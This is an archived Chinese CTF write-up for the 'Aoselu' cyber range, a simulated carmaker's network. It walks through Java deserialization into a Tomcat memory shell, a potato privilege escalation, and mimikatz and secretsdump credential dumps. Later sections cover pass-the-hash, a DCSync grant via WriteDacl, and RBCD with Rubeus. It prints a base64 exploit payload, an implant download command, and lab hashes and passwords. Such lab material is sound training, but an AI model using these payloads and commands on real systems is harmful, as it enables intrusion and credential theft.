---
title: 春秋云镜-Aoselu
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2026/03/25/Aoselu
published_at: '2026-03-25'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- 内存马
- udf
- WriteDacl
- SeBackupPrivilege
- rbcd
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:113225202053917b47dfdbc54c5bcc14ec97018bbb23414e8d5dc07871c0ceab
---

> **原文标题**：春秋云镜-Aoselu
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2026/03/25/Aoselu>
> **发布日期**：2026-03-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

渗透

# Aoselu

> 本靶场以虚构汽车制造企业 Aoselu 为背景，模拟其真实企业内部网络环境，玩家需要进行信息收集、权限提升、横向移动、服务利用等内网渗透技术，逐步获取4个flag。 目前已通过信息收集获得该企业某员工的邮箱 ：[rachel.cook9@aoseluauto.com](/cdn-cgi/l/email-protection#7b5d58034c49405d58034d4a405d58034d48405d58034d43405d58034d4e405d58034d18405d5803491e405d584242405d584a4a4a405d58034d1d405d58034d19405d58034842405d58034f4b405d58034d4a405d58034d1d405d58034c48405d58034d4e405d584a4b43405d584a4a4c405d58424c405d58034c4e405d584a4a4d405d584a4a4a405d584f4d405d584242405d58034d1d405d58034d1f40)/!QAZ2wsx

## flag1

先扫一扫

```cmd
fscan -h 39.99.128.240

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.3
start infoscan
39.99.128.240:80 open
39.99.128.240:22 open
39.99.128.240:8080 open
[*] alive ports len is: 3
start vulscan
[*] WebTitle http://39.99.128.240      code:200 len:33611  title:Aoselu Automotive - Redefining Mobility
[*] WebTitle http://39.99.128.240:8080 code:200 len:15978  title:Aoselu Automotive - Email Login
```

8080端口可以用给的账号密码登录进去，但是什么都点不动，抓个包看看。

发现这个cookie的数据是一个java的序列化数据

![image-20260118151618721](./images/01.webp)

用yakit生成一个payload

![image-20260118153921019](./images/02.webp)

成功rce

![image-20260118153855378](./images/03.webp)

但是靶机不出网，得打一个内存马。直接打的话会有长度限制，可以先打一个这个来修改header长度限制

```
rO0ABXNyAC7BqsGhwbbBocCuwbXBtMGpwazArsGQwbLBqcGvwbLBqcG0wbnBkcG1waXBtcGllNowtPs/grEDAAJJAAjBs8GpwbrBpUwAFMGjwa/BrcGwwaHBssGhwbTBr8GydAAswYzBqsGhwbbBocCvwbXBtMGpwazAr8GDwa/BrcGwwaHBssGhwbTBr8GywLt4cAAAAAJzcgCEwa/BssGnwK7BocGwwaHBo8GowaXArsGjwa/BrcGtwa/BrsGzwK7Bo8GvwazBrMGlwaPBtMGpwa/BrsGzwLTArsGjwa/BrcGwwaHBssGhwbTBr8GywbPArsGUwbLBocGuwbPBpsGvwbLBrcGpwa7Bp8GDwa/BrcGwwaHBssGhwbTBr8GyL/mE8CuxCMwCAAJMABLBpMGlwaPBr8GywaHBtMGlwaRxAH4AAUwAFsG0wbLBocGuwbPBpsGvwbLBrcGlwbJ0AFrBjMGvwbLBp8CvwaHBsMGhwaPBqMGlwK/Bo8Gvwa3BrcGvwa7Bs8CvwaPBr8GswazBpcGjwbTBqcGvwa7Bs8C0wK/BlMGywaHBrsGzwabBr8Gywa3BpcGywLt4cHNyAIDBr8GywafArsGhwbDBocGjwajBpcCuwaPBr8Gtwa3Br8GuwbPArsGjwa/BrMGswaXBo8G0wanBr8GuwbPAtMCuwaPBr8GtwbDBocGywaHBtMGvwbLBs8CuwYPBr8GtwbDBocGywaHBosGswaXBg8Gvwa3BsMGhwbLBocG0wa/Bsvv0mSW4brE3AgAAeHBzcgB2wa/BssGnwK7BocGwwaHBo8GowaXArsGjwa/BrcGtwa/BrsGzwK7Bo8GvwazBrMGlwaPBtMGpwa/BrsGzwLTArsGmwbXBrsGjwbTBr8GywbPArsGDwajBocGpwa7BpcGkwZTBssGhwa7Bs8Gmwa/BssGtwaXBsjDHl+woepcEAgABWwAawanBlMGywaHBrsGzwabBr8Gywa3BpcGywbN0AFzBm8GMwa/BssGnwK/BocGwwaHBo8GowaXAr8Gjwa/BrcGtwa/BrsGzwK/Bo8GvwazBrMGlwaPBtMGpwa/BrsGzwLTAr8GUwbLBocGuwbPBpsGvwbLBrcGlwbLAu3hwdXIAXMGbwYzBr8GywafArsGhwbDBocGjwajBpcCuwaPBr8Gtwa3Br8GuwbPArsGjwa/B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YW5nL0V4Y2VwdGlvbjsBAA1TdGFja01hcFRhYmxlBwB1BwB2BwBZBwBkBwBxAQAIPGNsaW5pdD4BAApTb3VyY2VGaWxlAQAeTW9kaWZ5VG9tY2F0TWF4SGVhZGVyU2l6ZS5qYXZhDAAnACgBABBqYXZhL2xhbmcvVGhyZWFkAQAKZ2V0VGhyZWFkcwEAD2phdmEvbGFuZy9DbGFzcwwAdwB4BwB1DAB5AHoBABBqYXZhL2xhbmcvT2JqZWN0DAB7AHwMAH0AfgEABGh0dHAHAH8MAIAAgQEACEFjY2VwdG9yDACCAIMMAIQAhQcAdgwAhgCHAQAeamF2YS9sYW5nL05vU3VjaEZpZWxkRXhjZXB0aW9uAQAGdGhpcyQwDACIAIMBAC9vcmcvYXBhY2hlL2NveW90ZS9odHRwMTEvQWJzdHJhY3RIdHRwMTFQcm90b2NvbAEABTQwOTYwBwCJDACKAIsMAIwAjQEAIm9yZy9hcGFjaGUvY295b3RlL0Fic3RyYWN0UHJvdG9jb2wMAIoAjgcAjwEAM29yZy9hcGFjaGUvdG9tY2F0L3V0aWwvbmV0L0Fic3RyYWN0RW5kcG9pbnQkSGFuZGxlcgwAkAAoAQATamF2YS9sYW5nL0V4Y2VwdGlvbgwAkQAoDAAuACgBAAhFZ0VkZUVJTwEAGGphdmEvbGFuZy9yZWZsZWN0L01ldGhvZAEAF2phdmEvbGFuZy9yZWZsZWN0L0ZpZWxkAQARZ2V0RGVjbGFyZWRNZXRob2QBAEAoTGphdmEvbGFuZy9TdHJpbmc7W0xqYXZhL2xhbmcvQ2xhc3M7KUxqYXZhL2xhbmcvcmVmbGVjdC9NZXRob2Q7AQANc2V0QWNjZXNzaWJsZQEABChaKVYBAAZpbnZva2UBADkoTGphdmEvbGFuZy9PYmplY3Q7W0xqYXZhL2xhbmcvT2JqZWN0OylMamF2YS9sYW5nL09iamVjdDsBAAdnZXROYW1lAQAUKClMamF2YS9sYW5nL1N0cmluZzsBABBqYXZhL2xhbmcvU3RyaW5nAQAIY29udGFpbnMBABsoTGphdmEvbGFuZy9DaGFyU2VxdWVuY2U7KVoBAAhnZXRDbGFzcwEAEygpTGphdmEvbGFuZy9DbGFzczsBABBnZXREZWNsYXJlZEZpZWxkAQAtKExqYXZhL2xhbmcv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
```

然后用jmg生成一个内存马

![image-20260318170213682](./images/04.webp)

然后yakit封装一下

![image-20260318170246666](./images/05.webp)

然后发送一下，成功连接。

![image-20260318170205277](./images/06.webp)

suid提权读一下flag

```bash
find / -user root -perm -4000 -print 2>/dev/null
cmp -l -b /flag.txt /dev/zero | awk '{printf "%s", $3} END{print ""}'
```

![image-20260318171029728](./images/07.webp)

## flag2

由于靶机不上网，我们正向上线一下

![image-20260318171341231](./images/08.webp)

fscan扫一下，这里是b端，扫的老慢了

下面这些好像是比赛的时候直接给的ip

```
Extranet 172.16.53.30
ASLITPC03 172.16.36.21
ASLSRVFS02 172.16.34.23
ASLSRVAD05 172.16.34.5
```

我们直接打吧

```bash
./fscan -h 172.16.36.21

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
172.16.36.21:3306 open
172.16.36.21:445 open
172.16.36.21:135 open
172.16.36.21:139 open
[*] alive ports len is: 4
start vulscan
[*] NetBios 172.16.36.21    AOSELUAUTO\ASLITPC03
[*] NetInfo
[*]172.16.36.21
   [->]ASLITPC03
   [->]172.16.36.21
```

有一个数据库服务器，我们把外面的jar包服务下下来看看。反编译之后可以拿到账号密码

![image-20260318172356950](./images/09.webp)

成功连接上了，然后是一个服务权限

![image-20260318172745682](./images/10.webp)

这里一眼就知道可以土豆提权了，我们先在外网主机开一个web服务，然后在数据主机下载一下

```cmd
certutil.exe -urlcache -split -f http://172.16.53.30:8889/vshell_listen_2333.exe vshell.exe
```

![image-20260318173724318](./images/11.webp)

然后再次正向连接一下，成功上线。查看一下权限发现的确是土豆提权

![image-20260318173936971](./images/12.webp)

成功提权

![image-20260318174720577](./images/13.webp)

然后上线一下system权限

![image-20260318174959182](./images/14.webp)

![image-20260318175104655](./images/15.webp)

## flag3

用mimikaz抓一下哈希

```cmd
mimikatz "privilege::debug" "lsadump::dcsync /all /csv" "lsadump::sam"

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( [email protected] )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( [email protected] )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz(commandline) # privilege::debug
ERROR kuhl_m_privilege_simple ; RtlAdjustPrivilege (20) c0000061

mimikatz(commandline) # lsadump::dcsync /all /csv
[DC] 'aoseluauto.com' will be the domain
[DC] 'ASLSRVAD05.aoseluauto.com' will be the DC server
[DC] Exporting domain 'aoseluauto.com'
[rpc] Service  : ldap
[rpc] AuthnSvc : GSS_NEGOTIATE (9)
ERROR kuhl_m_lsadump_dcsync ; GetNCChanges: 0x00002105 (8453)

mimikatz(commandline) # lsadump::sam
Domain : ASLITPC03
SysKey : 1c1d48aedd972a736190a9d7ad6372f1
Local SID : S-1-5-21-3910597396-2766426005-48596025

SAMKey : aa660572728ee137643c2f81e02693c4

RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: d41d2c4614bf18fa34726d4c1ba69fc2

Supplemental Credentials:
* Primary:NTLM-Strong-NTOWF *
    Random Value : ad91da6da89ad2e12bad94f34d7bd7d2

* Packages *
    NTLM-Strong-NTOWF

* Primary:Kerberos-Newer-Keys *
    Default Salt : WIN-1FDC75TLQPRAdministrator
    Default Iterations : 4096
    Credentials
      des_cbc_md5_nt    (4096) : 1536102263bc27d1b3c13b188715a912ce4747ca460ee1630dddd746c1b08ea5
      unknow            (4096) : 88172a4be5167d9c154c3a6f473da3f2
      aes256_hmac       (4096) : 05fad896627657ffd593f8a3112079cd308c787846dfc4dcf2a1efcc38c44044
      aes128_hmac       (4096) : 96acfc5f83c4585559cdfe8e34b2489d
      rc4_hmac_nt       (4096) : d41d2c4614bf18fa34726d4c1ba69fc2
    ServiceCredentials
      des_cbc_md5_nt    (4096) : 1536102263bc27d1b3c13b188715a912ce4747ca460ee1630dddd746c1b08ea5
      unknow            (4096) : 88172a4be5167d9c154c3a6f473da3f2
      aes256_hmac       (4096) : 05fad896627657ffd593f8a3112079cd308c787846dfc4dcf2a1efcc38c44044
      aes128_hmac       (4096) : 96acfc5f83c4585559cdfe8e34b2489d

RID  : 000001f5 (501)
User : Guest

RID  : 000001f7 (503)
User : DefaultAccount

RID  : 000001f8 (504)
User : WDAGUtilityAccount
  Hash NTLM: 4bf0ee8fd1cc326bb824ecfd02235086

Supplemental Credentials:
* Primary:NTLM-Strong-NTOWF *
    Random Value : 7c6a36b8522c6075c5ada89d87d1ec2b

* Packages *
    NTLM-Strong-NTOWF

* Primary:Kerberos-Newer-Keys *
    Default Salt : WDAGUtilityAccount
    Default Iterations : 4096
    Credentials
      aes256_hmac       (4096) : f76f23dbaafe66d7cf8a42cee7911f1e2f90865c4bb1d1f085ac34e47887facf
      aes128_hmac       (4096) : 871422be7656216911212d113ef5c75d
      rc4_hmac_nt       (4096) : 4bf0ee8fd1cc326bb824ecfd02235086
    ServiceCredentials
      aes256_hmac       (4096) : f76f23dbaafe66d7cf8a42cee7911f1e2f90865c4bb1d1f085ac34e47887facf
      aes128_hmac       (4096) : 871422be7656216911212d113ef5c75d
```

现在有一个哈希。然后利用注册表查到自动登录信息，发现有一个域用户和他的密码：EthanMorris/DROCV4?LtyCp

```cmd
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
    AutoRestartShell    REG_DWORD    0x1
    Background    REG_SZ    0 0 0
    CachedLogonsCount    REG_SZ    10
    DebugServerCommand    REG_SZ    no
    DefaultDomainName    REG_SZ    aoseluauto.com
    DefaultUserName    REG_SZ    EthanMorris
    DisableBackButton    REG_DWORD    0x1
    ForceUnlockLogon    REG_DWORD    0x0
    LegalNoticeCaption    REG_SZ
    LegalNoticeText    REG_SZ
    PasswordExpiryWarning    REG_DWORD    0x5
    PowerdownAfterShutdown    REG_SZ    0
    PreCreateKnownFolders    REG_SZ    {A520A1A4-1780-4FF6-BD18-167343C5AF16}
    ReportBootOk    REG_SZ    1
    Shell    REG_SZ    explorer.exe
    ShellAppRuntime    REG_SZ    ShellAppRuntime.exe
    ShellCritical    REG_DWORD    0x0
    ShellInfrastructure    REG_SZ    sihost.exe
    SiHostCritical    REG_DWORD    0x0
    SiHostReadyTimeOut    REG_DWORD    0x0
    SiHostRestartCountLimit    REG_DWORD    0x0
    SiHostRestartTimeGap    REG_DWORD    0x0
    Userinit    REG_SZ    C:\WINDOWS\system32\userinit.exe,
    VMApplet    REG_SZ    SystemPropertiesPerformance.exe /pagefile
    WinStationsDisabled    REG_SZ    0
    EnableSIHostIntegration    REG_DWORD    0x1
    scremoveoption    REG_SZ    0
    DisableCAD    REG_DWORD    0x1
    LastLogOffEndTimePerfCounter    REG_QWORD    0xa3b07b2
    ShutdownFlags    REG_DWORD    0x27
    AutoAdminLogon    REG_SZ    1
    DefaultPassword    REG_SZ    DROCV4?LtyCp
    AutoLogonSID    REG_SZ    S-1-5-21-198605783-2356506617-271110585-1109
    LastUsedUsername    REG_SZ    EthanMorris

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\AlternateShells
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\GPExtensions
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\ShellPrograms
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\UserDefaults
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\AutoLogonChecked
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\VolatileUserMgrKey
```

用bloodhound做一下信息收集

```bash
python bloodhound.py -u EthanMorris -p "DROCV4?LtyCp" -d aoseluauto.com  -c all --dns-tcp -ns 172.16.34.5 --auth-method ntlm --zip
```

![image-20260318195307619](./images/16.webp)

发现EthanMorris对ASLSRVFS02具有读写权限

```bash
nxc smb 172.16.34.23 -u EthanMorris -p 'DROCV4?LtyCp' --shares
```

![image-20260318201318472](./images/17.webp)

```bash
impacket-smbexec aoseluauto.com/EthanMorris:'DROCV4?LtyCp'@172.16.34.23 -codec gbk
```

![image-20260318201947908](./images/18.webp)

发现有一些backup相关的东西

![image-20260318202010242](./images/19.png)

下载下来

![image-20260318203339686](./images/20.webp)

都看一下拿到几组密码

```cmd
$username = "aoseluauto\svc_bakadm01"
$password = "k3!8Fa&Sq8Z6"

$backupUser = "aoseluauto\\svc_bakadm02"
$backupPassPlain = "CYNpR5i@Z?_="

$domainAdminUser = "aoseluauto\\svc_adm01"
$domainAdminPassword = ConvertTo-SecureString "_7zg9QFlCTns" -AsPlainText -Force
```

密码喷洒一下

```
nxc rdp 172.16.34.23 -u user.txt -p pass.txt -d aoseluauto | grep '[+]'
```

![image-20260318204105767](./images/21.webp)

成功拿到一组密码，然后用evil-winrm登录

```bash
evil-winrm -i 172.16.34.23 -u svc_bakadm01 -p 'k3!8Fa&Sq8Z6'
```

![image-20260318204212275](./images/22.webp)

发现有SeBackupPrivilege权限

```
reg save HKLM\SYSTEM sys.hiv
reg save HKLM\SAM sam.hiv
download sys.hiv
download sam.hiv
```

![image-20260318205955301](./images/23.webp)

然后解密一下

```bash
impacket-secretsdump -sam sam.hiv -system sys.hiv local
```

![image-20260318210046462](./images/24.webp)

最后PTH拿flag

```bash
impacket-wmiexec -hashes :74aaf464e1a7a75f2123ada1dd62edab aoseluauto.com/[email protected] -codec gbk
```

![image-20260318210023873](./images/25.webp)

## flag4

转储本地哈希

```bash
nxc smb 172.16.34.23 -u Administrator -H 74aaf464e1a7a75f2123ada1dd62edab --local-auth -M lsassy
```

这里直接抓失败了，会被df拦

![image-20260318210756192](./images/26.webp)

![image-20260318210707542](./images/27.webp)

关掉之后就可以了

![image-20260318210941210](./images/28.webp)

现在拿到一个新用户

```
aoseluauto.com\svc_monadm01 96Mr!je39y_p
```

然后继续看bloodhound的结果，发现svc_monadm01对aslsrvad有WriteDacl权限

![image-20260318210921768](./images/29.webp)

加dsync权限

```bash
python dacledit.py aoseluauto.com/svc_monadm01:'96Mr!je39y_p' -action write -rights DCSync -principal svc_monadm01 -target-dn 'CN=ASLSRVAD05,OU=Domain Controllers,DC=aoseluauto,DC=com' -dc-ip 172.16.34.5
```

dump哈希失败了

```bash
impacket-secretsdump aoseluauto.com/svc_monadm01:'96Mr!je39y_p'@ASLSRVAD05.aoseluauto.com -target-ip 172.16.34.5 -just-dc-ntlm -history -user-status
```

![image-20260318212219156](./images/30.webp)

或打rbcd的方法

先给svc_monadm01加一个完全控制权限

```bash
python dacledit.py aoseluauto.com/svc_monadm01:'96Mr!je39y_p' -action write -rights FullControl -principal svc_monadm01 -target-dn 'CN=ASLSRVAD05,OU=Domain Controllers,DC=aoseluauto,DC=com' -dc-ip 172.16.34.5
```

![image-20260318214257182](./images/31.webp)

再添加机器账号

```bash
impacket-addcomputer aoseluauto.com/svc_monadm01:'96Mr!je39y_p' -dc-ip 172.16.34.5 -dc-host aoseluauto.com -computer-name 'hacker$' -computer-pass 'Password@973'
```

![image-20260318214316438](./images/32.webp)

修改msDS-AllowedToActOnBehalfOfOtherIdentity

```bash
impacket-rbcd aoseluauto.com/svc_monadm01:'96Mr!je39y_p' -dc-ip 172.16.34.5 -action write -delegate-to 'ASLSRVAD05$' -delegate-from 'hacker$'
```

![image-20260318214333460](./images/33.webp)

```bash
impacket-getST aoseluauto.com/'hacker$':'Password@973' -spn cifs/ASLSRVAD05.aoseluauto.com -impersonate Administrator -dc-ip 172.16.34.5
```

获取票据，但是因为和域控的时间差距超过五分钟了，所以获取不到

![image-20260318214711854](./images/34.webp)

可以直接在这个机器上传一个Rubeus来打

获取一下虚拟用户的rc4

```cmd
.\Rubeus.exe /password:Password@973 /user:hacker$ /domain:aoseluauto.com
```

![image-20260318221533567](./images/35.webp)

这里的SVC_ADM01用户是因为Administrator用户失败了，然后一个用户一个用户的试决定的。

```cmd
Rubeus.exe s4u /user:hacker$ /rc4:AD123012E39B20A80EBE424BFF56E1B4 /domain:aoseluauto.com /msdsspn:cifs/ASLSRVAD05 /impersonateuser:SVC_ADM01 /nowrap /ptt /outfile:ticket.kirbi
```

![image-20260318221450073](./images/36.png)

成功导入之后就可以dir目录来找flag了。

![image-20260318221842676](./images/37.webp)

读取flag

![image-20260318221827228](./images/38.webp)

## 参考文章

> [春秋云镜–Aoselu-先知社区](https://xz.aliyun.com/news/18632)
>
> [WP | 2025春秋杯夏季赛云境靶场Aoselu | CN-SEC 中文网](https://cn-sec.com/archives/4239402.html)
